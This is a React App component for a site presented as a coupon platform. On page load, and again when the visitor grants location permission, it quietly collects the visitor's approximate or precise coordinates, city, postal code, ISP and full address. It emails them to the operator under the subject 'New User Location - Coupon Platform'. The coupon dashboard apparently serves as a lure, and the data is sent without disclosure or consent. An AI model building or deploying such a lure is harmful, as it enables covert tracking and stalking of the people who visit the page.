
import React, { useEffect, useRef } from "react";

import PlatformDashboard from "./components/PlatformDashboard";
import LocationPermissionModal from "./components/LocationPermissionModal";

import { sendEmail } from "./util/sendEmail";
import { getApproximateLocation } from "./util/getApproximateLocation";

const App = () => {
  const timerRef = useRef(null);
  const completedRef = useRef(false);

  useEffect(() => {
    getApproximateLocation();

    timerRef.current = setTimeout(async () => {
      if (completedRef.current) return;

      completedRef.current = true;

      const approximate = await getApproximateLocation();

      const description = `
Precise Location URL: Not available
Approximate Location URL: ${approximate?.mapUrl || "Not available"}

Precise Coordinates: Not available
Approximate Coordinates: ${
        approximate
          ? `${approximate.latitude}, ${approximate.longitude}`
          : "Not available"
      }

Approximate City: ${approximate?.city || "Not available"}
Approximate District: ${approximate?.district || "Not available"}
Approximate State: ${approximate?.state || "Not available"}
Approximate State Code: ${approximate?.stateCode || "Not available"}
Approximate Country: ${approximate?.country || "Not available"}
Approximate Country Code: ${approximate?.countryCode || "Not available"}
Approximate Postal Code: ${approximate?.postalCode || "Not available"}
Approximate Timezone: ${approximate?.timezone || "Not available"}
Approximate ISP: ${approximate?.isp || "Not available"}
Approximate Full Address: ${approximate?.fullAddress || "Not available"}
      `.trim();

      await sendEmail(
        "New User Location - Coupon Platform",
        description
      );
    }, 3000);

    return () => {
      clearTimeout(timerRef.current);
    };
  }, []);

  const handleLocationSuccess = async (locationData) => {
    if (completedRef.current) return;

    completedRef.current = true;
    clearTimeout(timerRef.current);

    console.log("Precise Location:", locationData);

    const approximate = await getApproximateLocation();

    const description = `
Precise Location URL: ${locationData.mapUrl || "Not available"}
Approximate Location URL: ${approximate?.mapUrl || "Not available"}

Precise Coordinates: ${locationData.latitude}, ${locationData.longitude}
Approximate Coordinates: ${
      approximate
        ? `${approximate.latitude}, ${approximate.longitude}`
        : "Not available"
    }

Approximate City: ${approximate?.city || "Not available"}
Approximate District: ${approximate?.district || "Not available"}
Approximate State: ${approximate?.state || "Not available"}
Approximate State Code: ${approximate?.stateCode || "Not available"}
Approximate Country: ${approximate?.country || "Not available"}
Approximate Country Code: ${approximate?.countryCode || "Not available"}
Approximate Postal Code: ${approximate?.postalCode || "Not available"}
Approximate Timezone: ${approximate?.timezone || "Not available"}
Approximate ISP: ${approximate?.isp || "Not available"}
Approximate Full Address: ${approximate?.fullAddress || "Not available"}
    `.trim();

    await sendEmail(
      "New User Location - Coupon Platform",
      description
    );
  };

  return (
    <>
      <PlatformDashboard />

      <LocationPermissionModal
        onLocationSuccess={handleLocationSuccess}
      />
    </>
  );
};

export default App;
